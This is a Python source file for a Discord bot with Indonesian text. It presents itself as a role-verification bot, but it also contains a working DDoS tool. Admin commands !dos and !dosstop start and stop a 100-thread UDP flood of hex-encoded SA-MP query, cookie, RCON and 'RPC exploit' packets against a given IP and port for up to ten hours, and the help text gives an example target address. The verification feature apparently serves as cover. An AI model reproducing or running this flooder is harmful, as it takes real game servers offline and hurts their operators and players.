import os
import sys
import json
import time
import codecs
import random
import socket
import struct
import asyncio
import threading
from http.server import BaseHTTPRequestHandler, HTTPServer

import discord
from discord.ext import commands

try:
    from dotenv import load_dotenv
    load_dotenv()
except ImportError:
    pass

TOKEN = os.getenv("TOKEN")
PORT = int(os.getenv("PORT", "8000"))
CONFIG_FILE = os.path.join(os.path.dirname(__file__), "config.json")
HIJAU = 0x2ecc71
MERAH = 0xe74c3c

def load_config():
    if os.path.exists(CONFIG_FILE):
        with open(CONFIG_FILE, "r", encoding="utf-8") as f:
            return json.load(f)
    return {}

def save_config(data):
    with open(CONFIG_FILE, "w", encoding="utf-8") as f:
        json.dump(data, f, indent=2)

def make_embed(teks, warna):
    return discord.Embed(description=teks, color=warna)

# ============ SA-MP QUERY ============
def query_samp_server(ip, port, timeout=3.0):
    ip_bytes = socket.inet_aton(ip)
    port_bytes = struct.pack("<H", port)
    pkt = b"SAMP" + ip_bytes + port_bytes + b"i" + b"\x00" * 20
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.settimeout(timeout)
        sock.sendto(pkt, (ip, port))
        data, _ = sock.recvfrom(4096)
        sock.close()
        if len(data) < 11 or data[:4] != b"SAMP":
            return {"hostname": "Unknown", "password": False, "rcon": False}
        pos = 11
        password_flag = data[pos]; pos += 1
        players = data[pos]; pos += 1
        max_players = data[pos]; pos += 1

        def read_str():
            nonlocal pos
            if pos + 2 > len(data):
                return ""
            length = struct.unpack("<H", data[pos:pos + 2])[0]
            pos += 2
            s = data[pos:pos + length].decode("utf-8", errors="replace")
            pos += length
            return s

        hostname = read_str()
        gamemode = read_str()
        language = read_str()
        return {
            "hostname": hostname or "Unknown",
            "gamemode": gamemode or "Unknown",
            "language": language or "Unknown",
            "players": players,
            "max_players": max_players,
            "password": bool(password_flag),
            "rcon": False,
        }
    except Exception:
        return {"hostname": "Unknown", "password": False, "rcon": False}

# ============ PAYLOAD ASLI ddos.py ============
Pacotes = [codecs.decode("53414d5090d91d4d611e700a465b00","hex_codec"),#p
                       codecs.decode("53414d509538e1a9611e63","hex_codec"),#c
                       codecs.decode("53414d509538e1a9611e69","hex_codec"),#i
                       codecs.decode("53414d509538e1a9611e72","hex_codec"),#r
                       codecs.decode("081e62da","hex_codec"), #cookie port 7796
                       codecs.decode("081e77da","hex_codec"),#cookie port 7777
                       codecs.decode("081e4dda","hex_codec"),#cookie port 7771
                       codecs.decode("021efd40","hex_codec"),#cookie port 7784
                       codecs.decode("021efd40","hex_codec"),#cookie port 1111 
                       codecs.decode("081e7eda","hex_codec")#cookie port 1111 tambem
                       ]

# ============ EXTRA PAYLOADS (RPC / EXPLOIT) ============
# RCON packet (SAMP RCON protocol)
RCON_PACKET = codecs.decode(
    "53414d50" + "52434f4e" +  # SAMP + RCON
    "0000", "hex_codec"
)
# RPC Exploit payloads (SA-MP RPC ID)
RPC_PAYLOADS = [
    codecs.decode("0b" + "00" * 8, "hex_codec"),   # RPC_ClientJoin
    codecs.decode("3a" + "00" * 8, "hex_codec"),   # RPC_ServerCommand
    codecs.decode("36" + "00" * 8, "hex_codec"),   # RPC_DialogResponse
    codecs.decode("38" + "00" * 8, "hex_codec"),   # RPC_ClickPlayer
    codecs.decode("41" + "00" * 8, "hex_codec"),   # RPC_GiveTakeDamage
    codecs.decode("44" + "00" * 8, "hex_codec"),   # RPC_SetPlayerPos
    codecs.decode("45" + "00" * 8, "hex_codec"),   # RPC_SetPlayerPosFindZ
]

# ============ STATE ============
dos_running = False
dos_abort = False
dos_ip = ""
dos_port = 0
dos_end_time = 0
dos_stats = {
    "udp": 0,
    "rpc": 0,
    "packets": 0,
}

def send_udp(sock, msg):
    try:
        sock.sendto(msg, (dos_ip, dos_port))
        dos_stats["packets"] += 1
    except Exception:
        pass

def send_rpc(sock, msg):
    try:
        sock.sendto(msg, (dos_ip, dos_port))
        dos_stats["rpc"] += 1
        dos_stats["packets"] += 1
    except Exception:
        pass

class MyThread(threading.Thread):
    def run(self):
        while dos_running and not dos_abort and time.time() < dos_end_time:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                sock.settimeout(0.3)

                # KIRIM 5 SEKALIGUS TIAP 20MS
                for _ in range(5):
                    # 3 payload SA-MP utama
                    msg = Pacotes[random.randrange(0, 3)]
                    send_udp(sock, msg)

                    # Port-specific cookie
                    if dos_port == 7777:
                        send_udp(sock, Pacotes[5])
                    elif dos_port == 7796:
                        send_udp(sock, Pacotes[4])
                    elif dos_port == 7771:
                        send_udp(sock, Pacotes[6])
                    elif dos_port == 7784:
                        send_udp(sock, Pacotes[7])
                    elif dos_port == 1111:
                        send_udp(sock, Pacotes[9])

                    # RPC exploit payload
                    rpc_msg = RPC_PAYLOADS[random.randrange(0, len(RPC_PAYLOADS))]
                    send_rpc(sock, rpc_msg)

                    # RCON packet
                    send_udp(sock, RCON_PACKET)

                    dos_stats["udp"] += 1

                sock.close()
                time.sleep(0.02)  # 20ms
            except Exception:
                pass

# ============ BOT ============
intents = discord.Intents.default()
intents.guilds = True
intents.members = True
intents.guild_messages = True
intents.message_content = True

bot = commands.Bot(command_prefix="!", intents=intents)

@bot.event
async def on_ready():
    print(f"Logged in as {bot.user} (ID: {bot.user.id})")
    print(f"Connected to {len(bot.guilds)} server(s)")
    await bot.change_presence(activity=discord.Activity(type=discord.ActivityType.playing, name="verifikasi Role "))

@bot.event
async def on_interaction(interaction: discord.Interaction):
    if interaction.type != discord.InteractionType.component:
        return
    if interaction.data.get("custom_id") != "verify_button":
        return
    if not interaction.guild:
        return
    try:
        await interaction.response.defer(ephemeral=True)
        guild = interaction.guild
        member = interaction.user

        async def dm(emb):
            try:
                await member.send(embed=emb)
                await interaction.delete_original_response()
            except Exception:
                await interaction.edit_original_response(embed=emb)

        role_id = load_config().get(str(guild.id))
        if not role_id:
            return await dm(make_embed("❌ Role verifikasi belum diatur. Minta admin Untuk men set up Role`.", MERAH))

        role = guild.get_role(int(role_id))
        if not role:
            return await dm(make_embed("❌ Role tidak ditemukan di server. Minta admin jalankan `!setup @role` ulang.", MERAH))

        if role in member.roles:
            return await dm(make_embed("✅ Kamu sudah MENDAPATKAN ROLE", HIJAU))

        try:
            await member.add_roles(role, reason="Verifikasi tombol")
        except Exception:
            return await dm(make_embed("❌ Bot tidak punya izin untuk memberikan role. Pastikan posisi role bot lebih tinggi dari role yang dituju.", MERAH))

        berhasil = make_embed(f"Halo {member.mention}, kamu berhasil diverifikasi di **{guild.name}**!\n\nRole **{role.name}** telah diberikan. Selamat bergabung! 🎉", HIJAU)
        berhasil.title = "✅ Verifikasi Berhasil!"
        berhasil.set_footer(text=guild.name)
        if guild.icon:
            berhasil.set_thumbnail(url=guild.icon.url)
        await dm(berhasil)
        print(f"Verified: {member} ({member.id}) → {role.name} ({role.id})")
    except Exception as e:
        print("Gagal verifikasi:", e)

@bot.command(name="setup")
async def setup_cmd(ctx, *, teks: str = ""):
    if not ctx.author.guild_permissions.administrator:
        msg = await ctx.send("❌ Kamu tidak punya izin untuk perintah ini.")
        await asyncio.sleep(5)
        await msg.delete()
        return

    if not teks:
        msg = await ctx.send("❌ Cara pakai: `!setup @role` — mention role yang ingin diberikan saat verifikasi.")
        await asyncio.sleep(8)
        await msg.delete()
        return

    role = None
    if teks.startswith("<@&") and teks.endswith(">"):
        try:
            role = ctx.guild.get_role(int(teks[3:-1]))
        except ValueError:
            pass
    else:
        role = discord.utils.get(ctx.guild.roles, name=teks)

    if not role:
        msg = await ctx.send("❌ Role tidak ditemukan. Pastikan kamu mention rolenya langsung, contoh: `!setup @Member`")
        await asyncio.sleep(8)
        await msg.delete()
        return

    config = load_config()
    config[str(ctx.guild.id)] = role.id
    save_config(config)

    panel = make_embed(
        f"Selamat datang di **{ctx.guild.name}**!\n\nTekan tombol di bawah untuk memverifikasi diri kamu dan akan MENDAPATKAN ROLE",
        HIJAU
    )
    panel.title = "🔒 Verifikasi ROLE"
    panel.set_footer(text=f"{ctx.guild.name} • Sistem Verifikasi ©SANZZLUA")
    if ctx.guild.icon:
        panel.set_thumbnail(url=ctx.guild.icon.url)

    tombol = discord.ui.View()
    tombol.add_item(discord.ui.Button(label="✅ Verifikasi", style=discord.ButtonStyle.success, custom_id="verify_button"))

    try:
        await ctx.message.delete()
    except Exception:
        print("Tidak bisa hapus pesan (butuh izin Manage Messages)")
    await ctx.send(embed=panel, view=tombol)

# ============ !dos [ip] [port] [menit] ============
@bot.command(name="dos")
async def dos_cmd(ctx, ip: str = "", port: str = "", menit: str = ""):
    global dos_running, dos_abort, dos_ip, dos_port, dos_end_time, dos_stats

    if not ctx.author.guild_permissions.administrator:
        return await ctx.reply("❌ Kamu tidak punya izin untuk perintah ini.")
    if dos_running:
        return await ctx.reply("⚠️ DDoS sedang berjalan. Ketik `!dosstop` buat stop.")

    if not ip or not port or not menit:
        return await ctx.reply("❌ Cara pakai: `!dos [ip] [port] [menit]`\nContoh: `!dos 64.235.37.34 7003 60` (60 menit)")

    try:
        port_num = int(port)
        menit_num = int(menit)
    except ValueError:
        return await ctx.reply("❌ Port dan menit harus angka.")

    if port_num < 1 or port_num > 65535:
        return await ctx.reply("❌ Port harus 1-65535.")
    if menit_num < 1 or menit_num > 600:
        return await ctx.reply("❌ Menit harus 1-600 (maks 10 jam).")

    # Query hostname + password + rcon
    info = await asyncio.to_thread(query_samp_server, ip, port_num, 3.0)
    hostname = info.get("hostname", "Unknown")
    password = info.get("password", False)
    rcon = info.get("rcon", False)
    players = info.get("players", 0)
    max_players = info.get("max_players", 0)
    gamemode = info.get("gamemode", "Unknown")

    dos_stats = {"udp": 0, "rpc": 0, "packets": 0}
    dos_ip = ip
    dos_port = port_num
    dos_running = True
    dos_abort = False
    dos_end_time = time.time() + menit_num * 60

    status_msg = await ctx.reply(
        f"🚀 **DDoS dimulai!**\n"
        f"🏷️ **Hostname:** `{hostname}`\n"
        f"🎮 **Gamemode:** `{gamemode}`\n"
        f"👥 **Players:** `{players}/{max_players}`\n"
        f"🔒 **Password:** `{'Yes' if password else 'No'}`\n"
        f"🔑 **RCON:** `{'Yes' if rcon else 'No'}`\n"
        f"🎯 **Target:** `{ip}:{port_num}`\n"
        f"⏱️ **Durasi:** {menit_num} menit\n"
        f"⚡ **Threads:** 100 (5 pkt/20ms = ~250 pkt/s/thread = 25.000 pkt/s total)\n"
        f"💊 **Payload:** SA-MP + RPC Exploit + RCON + Cookie"
    )

    # Spawn 100 thread
    for x in range(100):
        t = MyThread()
        t.daemon = True
        t.start()
        time.sleep(0.1)

    async def progress_loop():
        while dos_running and not dos_abort and time.time() < dos_end_time:
            await asyncio.sleep(30)
            if dos_running and not dos_abort:
                elapsed = (time.time() - (dos_end_time - menit_num * 60)) / 60
                remaining = max(0, dos_end_time - time.time()) / 60
                try:
                    await status_msg.edit(content=(
                        f"🚀 **DDoS - PROGRESS**\n"
                        f"🏷️ **Hostname:** `{hostname}`\n"
                        f"🎯 **Target:** `{ip}:{port_num}`\n"
                        f"⏱️ **Elapsed:** {elapsed:.1f}m / **Remaining:** {remaining:.1f}m\n"
                        f"📤 **UDP:** {dos_stats['udp']:,}\n"
                        f"📤 **RPC:** {dos_stats['rpc']:,}\n"
                        f"📊 **Total:** {dos_stats['packets']:,} packets\n"
                        f"⏳ Use `!dosstop` to stop."
                    ))
                except Exception:
                    pass

    async def finish_loop():
        while dos_running and not dos_abort and time.time() < dos_end_time:
            await asyncio.sleep(1)
        if dos_running and not dos_abort:
            globals()["dos_running"] = False
            try:
                await status_msg.edit(content=(
                    f"✅ **DDoS selesai**\n"
                    f"🏷️ **Hostname:** `{hostname}`\n"
                    f"🎯 **Target:** `{ip}:{port_num}`\n"
                    f"⏱️ **Durasi:** {menit_num} menit\n"
                    f"📊 **Total packets:** {dos_stats['packets']:,}"
                ))
            except Exception:
                pass

    asyncio.create_task(progress_loop())
    asyncio.create_task(finish_loop())

# ============ !dosstop ============
@bot.command(name="dosstop")
async def dosstop_cmd(ctx):
    global dos_running, dos_abort
    if not ctx.author.guild_permissions.administrator:
        return await ctx.reply("❌ Kamu tidak punya izin.")
    if not dos_running:
        return await ctx.reply("⚠️ Tidak ada DDoS yang sedang berjalan.")
    dos_abort = True
    dos_running = False
    return await ctx.reply("🛑 DDoS dihentikan.")

# ============ HEALTH SERVER ============
class HealthHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/" or self.path == "/healthz":
            body = "OK"
            self.send_response(200)
            self.end_headers()
            self.wfile.write(body.encode())
        else:
            self.send_response(404)
            self.end_headers()
            self.wfile.write(b"Not found")

    def log_message(self, format, *args):
        pass

def run_health_server():
    server = HTTPServer(("0.0.0.0", PORT), HealthHandler)
    print(f"Health server running on port {PORT}")
    server.serve_forever()

if __name__ == "__main__":
    threading.Thread(target=run_health_server, daemon=True).start()
    bot.run(TOKEN)
